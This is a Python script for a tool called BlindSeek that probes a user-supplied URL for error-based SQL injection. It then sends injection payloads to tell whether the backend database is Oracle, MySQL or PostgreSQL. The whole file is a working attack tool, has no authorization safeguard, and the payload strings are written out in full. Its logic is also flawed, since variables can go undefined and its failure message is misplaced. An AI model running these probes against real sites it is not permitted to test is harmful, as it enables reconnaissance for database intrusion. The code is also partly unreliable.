import argparse
import requests

def print_banner():
    """Prints the BlindSeek ASCII art banner"""
    banner = """
██████╗ ██╗     ██╗███╗   ██╗██████╗ ███████╗███████╗███████╗██╗  ██╗
██╔══██╗██║     ██║████╗  ██║██╔══██╗██╔════╝██╔════╝██╔════╝██║ ██╔╝
██████╔╝██║     ██║██╔██╗ ██║██║  ██║███████╗█████╗  █████╗  █████╔╝ 
██╔══██╗██║     ██║██║╚██╗██║██║  ██║╚════██║██╔══╝  ██╔══╝  ██╔═██╗ 
██████╔╝███████╗██║██║ ╚████║██████╔╝███████║███████╗███████╗██║  ██╗
╚═════╝ ╚══════╝╚═╝╚═╝  ╚═══╝╚═════╝ ╚══════╝╚══════╝╚══════╝╚═╝  ╚═╝
Automated SQLi Database Fingerprinting & Behavioral Analysis Engine 
Current Version: v1.0.0 (Beta) 

Author: Nihal Raza
Github: https://github.com/nihalrza-work
Linkedin: https://www.linkedin.com/in/nihalrza/"""
    print(banner)

def main():
    
    #1. BANNER
    print_banner()

    # 2. Argument Parser
    parser = argparse.ArgumentParser(description="BlindSeek SQLi Fingerprinting")
    parser.add_argument("-u", "--url", required=True, help="Target URL")
    args = parser.parse_args()
    print("")

    # 3. HTTP Request Logic
    print(f"[*] Targeting: {args.url}")
    
    try:
        # Custom header to look like a real browser
        headers = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'}
        response = requests.get(args.url, headers=headers, timeout=10)
        
        
        print(f"[+] Connection successful! Status code: {response.status_code}")
        print(f"[+] Response size: {len(response.content)} bytes")
        
    except Exception as e:
        print(f"[-] Error connecting to target: {e}")
    
    # 4. TESTING PAYLOADS
    print("")
    print("")
    print("[*] Testing PAYLOADS :")
    print("")
    print("[1] Testing Error Based SQLi in URL Parameters")
    breaktest = requests.get(args.url+"%27", headers=headers, timeout=10)
    if breaktest.status_code != response.status_code :
        fixtest = requests.get(args.url+"%27+--%20", headers=headers, timeout=10)
        if fixtest.status_code == response.status_code :
            print("")
            print("    [+] ERROR BASED SQLi VULNERABILITY SUCCESFULLY FOUND! ")
            print("")
            print("    [>] ANALYZING BACKEND DATABASE ...")
            print("")
            print("")
            
            # CHECKING FOR ORACLE DATABASE -
            odCHECK = requests.get(args.url+"%27+%7C%7C+%28SELECT+%27%27+FROM+dual%29+--", headers=headers, timeout=10)
            if odCHECK.status_code == response.status_code :
                print("[+] BACKEND DATABASE FOUND : ORACLE")
            
            # CHECKING FOR MYSQL DATABASE -
            mysql_check = requests.get(args.url+"%27+AND+CONNECTION_ID%28%29%3DCONNECTION_ID%28%29+--%20", headers=headers, timeout=10)
            if mysql_check.status_code == response.status_code :
                print("[+] BACKEND DATABASE FOUND : MYSQL")
            
            # CHECKING FOR POSTGRE SQL DATABASE -
            postgre_check = requests.get(args.url+"%27+%7C%7C+%28SELECT+pg_sleep%280%29%29+--", headers=headers, timeout=10)
            if postgre_check.status_code == response.status_code :
                print("[+] BACKEND DATABASE FOUND : POSTGRE SQL")
    
    else :
        print("[-] UNABLE TO IDENTIFY THE BACKEND DATABASE :()")



            
if __name__ == "__main__":
    main()